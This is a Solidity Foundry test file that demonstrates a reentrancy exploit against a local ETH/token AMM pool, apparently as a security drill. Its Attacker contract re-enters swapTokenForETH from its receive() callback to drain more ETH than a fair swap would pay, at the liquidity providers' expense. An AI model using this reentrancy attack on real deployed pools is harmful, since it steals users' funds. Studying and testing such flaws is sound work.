// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";
import {ETHTokenPool} from "../../src/DexAmmLogic/ETHTokenPool.sol";
import {DrillToken} from "../../src/DrillToken.sol";

contract ETHTokenPoolTest is Test {
    DrillToken token;
    ETHTokenPool pool;
    Attacker attacker;

    address deployer = makeAddr("deployer");
    uint256 constant INITIAL_ETH = 50 ether;
    uint256 constant INITIAL_TOKEN = 50e18;
    uint256 constant SWAP = 10e18;

    function setUp() public {
        startHoax(deployer);
        token = new DrillToken();
        pool = new ETHTokenPool(address(token));
        token.approve(address(pool), INITIAL_TOKEN);
        pool.addLiquidity{value: INITIAL_ETH}(INITIAL_TOKEN);

        attacker = new Attacker(token, pool);
        token.transfer(address(attacker), 60e18); // 1 swap + 5 reentries, 10 tokens each
        vm.stopPrank();
    }

    // sanity: one normal swap pays the fair price
    function test_normalSwap() public {
        attacker.attack(0);

        assertEq(address(attacker).balance, SWAP * INITIAL_ETH / (INITIAL_TOKEN + SWAP)); // 8.33 ETH
        assertEq(pool.reserveETH(), INITIAL_ETH - address(attacker).balance);
        assertEq(pool.reserveToken(), INITIAL_TOKEN + SWAP);
    }

    // exploit: 6 swaps of 10 tokens, 5 of them inside the callback
    function test_canReenter() public {
        attacker.attack(5);

        uint256 honest = 60e18 * INITIAL_ETH / (INITIAL_TOKEN + 60e18); // 27.27 ETH
        assertGt(address(attacker).balance, honest);          // attacker got more than an honest seller
        assertLt(pool.reserveETH(), INITIAL_ETH - honest);    // the LPs paid the difference
    }
}

contract Attacker {
    DrillToken immutable token;
    ETHTokenPool immutable pool;
    uint256 rounds;

    constructor(DrillToken _token, ETHTokenPool _pool) {
        token = _token;
        pool = _pool;
    }

    function attack(uint256 _reenters) public {
        rounds = _reenters;
        token.approve(address(pool), token.balanceOf(address(this)));
        pool.swapTokenForETH(10e18);
    }

    receive() external payable {
        if (rounds > 0) {
            rounds--;
            pool.swapTokenForETH(10e18);
        }
    }
}